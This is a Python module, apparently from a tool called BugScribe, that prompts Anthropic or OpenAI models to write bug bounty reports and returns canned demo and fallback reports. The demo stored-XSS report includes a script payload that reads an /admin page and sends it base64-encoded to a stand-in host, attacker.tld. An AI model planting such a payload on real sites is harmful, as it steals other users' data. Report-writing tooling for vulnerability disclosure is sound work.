import json
from typing import Any, Dict

from anthropic import AsyncAnthropic
from openai import AsyncOpenAI

from config import settings


def _build_system_prompt() -> str:
    """Build system prompt for the AI model."""
    try:
        return (
            "You are an expert bug bounty report writer with 10+ years experience on "
            "HackerOne and Bugcrowd. You write clear, professional, impactful reports "
            "that get triaged quickly and paid at maximum bounty. Always write in third "
            "person, professional English. Structure reports to maximize triage speed "
            "and bounty amount."
        )
    except Exception:
        return "You are an expert bug bounty report writer."


def _build_user_prompt(input_data: Dict[str, Any]) -> str:
    """Build user prompt with vulnerability context."""
    try:
        return (
            "Generate a professional bug bounty report using this data:\n"
            f"Raw Input: {input_data.get('raw_input')}\n"
            f"Vulnerability Type: {input_data.get('vuln_type')}\n"
            f"CVSS Score: {input_data.get('cvss_score')} ({input_data.get('cvss_vector')})\n"
            f"Target Domain: {input_data.get('target_domain')}\n"
            f"User Details: {input_data.get('user_provided_details')}\n\n"
            "Return a JSON object with fields:\n"
            "{"
            "\"title\", \"vulnerability_summary\", \"steps_to_reproduce\", "
            "\"proof_of_concept\", \"impact\", \"affected_component\", "
            "\"remediation\", \"references\", \"h1_report\", \"bc_report\""
            "}"
        )
    except Exception:
        return "Generate a professional bug bounty report in JSON."


def _fallback_report() -> Dict[str, Any]:
    """Return a fallback report structure."""
    try:
        return {
            "title": "Vulnerability Report",
            "vulnerability_summary": "The report could not be generated automatically.",
            "steps_to_reproduce": ["Provide additional details and retry."],
            "proof_of_concept": "N/A",
            "impact": "Impact analysis unavailable due to generation error.",
            "affected_component": "Unknown",
            "remediation": "Provide input details and regenerate.",
            "references": [],
            "h1_report": "Generation failed. Please retry with more details.",
            "bc_report": "Generation failed. Please retry with more details.",
        }
    except Exception:
        return {}


def _demo_report() -> Dict[str, Any]:
    """Return a realistic demo report for XSS on demo-shop.com."""
    return {
        "title": "Stored XSS in product reviews",
        "vulnerability_summary": "The application stores unescaped user input in product reviews on demo-shop.com, allowing persistent JavaScript execution in other users' browsers when viewing affected product pages.",
        "steps_to_reproduce": [
            "Login to demo account and navigate to any product page on https://demo-shop.com/product/42",
            "Submit a review with the payload: <script>fetch('/admin').then(r=>r.text()).then(t=>new Image().src='https://attacker.tld/?c='+btoa(t))</script>",
            "Log out and view the same product page in another browser session",
            "Observe the JavaScript executes in the victim context"
        ],
        "proof_of_concept": "Payload: <script>alert('BugScribe Demo')</script> stored in review body. Screenshots demonstrate persistent execution on product page.",
        "impact": "An attacker can execute arbitrary JavaScript in the context of demo-shop.com, enabling account takeover, session hijacking, CSRF token theft, and defacement. This impacts confidentiality and integrity of user accounts.",
        "affected_component": "Product review rendering on /product/{id}",
        "remediation": "Sanitize and escape user-generated content before rendering. Use a robust HTML sanitizer and context-aware escaping. Implement a Content Security Policy (CSP) to mitigate residual XSS.",
        "references": [
            "https://owasp.org/www-community/attacks/xss/",
            "https://cwe.mitre.org/data/definitions/79.html"
        ],
        "h1_report": "# Stored XSS in product reviews\n\n## Summary\nPersistent JavaScript execution due to unescaped user input in product reviews on demo-shop.com.\n\n## Steps to Reproduce\n1. Post payload in review\n2. View as another user\n\n## PoC\n<script>alert('BugScribe Demo')</script>\n\n## Impact\nAccount takeover and token theft likely.\n\n## Remediation\nSanitize and escape output; add CSP.\n\n## References\nOWASP XSS, CWE-79",
        "bc_report": "Title: Stored XSS in product reviews\n\nSummary:\nPersistent XSS due to unescaped review content.\n\nSteps:\n1) Post payload\n2) View as another user\n\nPoC:\n<script>alert('BugScribe Demo')</script>\n\nImpact:\nSession hijacking and account takeover.\n\nRemediation:\nSanitize and escape, deploy CSP.\n\nReferences:\nOWASP XSS, CWE-79"
    }


async def generate_report(input_data: Dict[str, Any], provider: str = "anthropic") -> Dict[str, Any]:
    """Generate a bug bounty report using the configured AI provider."""
    try:
        if not settings.anthropic_api_key or str(settings.anthropic_api_key).lower().startswith("demo"):
            return _demo_report()
        system_prompt = _build_system_prompt()
        user_prompt = _build_user_prompt(input_data)
        if provider == "openai":
            client = AsyncOpenAI(api_key=settings.openai_api_key)
            response = await client.chat.completions.create(
                model="gpt-4o",
                messages=[
                    {"role": "system", "content": system_prompt},
                    {"role": "user", "content": user_prompt},
                ],
                response_format={"type": "json_object"},
                temperature=0.2,
            )
            content = response.choices[0].message.content or "{}"
        else:
            client = AsyncAnthropic(api_key=settings.anthropic_api_key)
            response = await client.messages.create(
                model="claude-sonnet-4-20250514",
                max_tokens=2000,
                temperature=0.2,
                system=system_prompt,
                messages=[{"role": "user", "content": user_prompt}],
            )
            content = response.content[0].text if response.content else "{}"
        parsed = json.loads(content)
        if not isinstance(parsed, dict):
            return _fallback_report()
        return parsed
    except Exception:
        return _fallback_report()
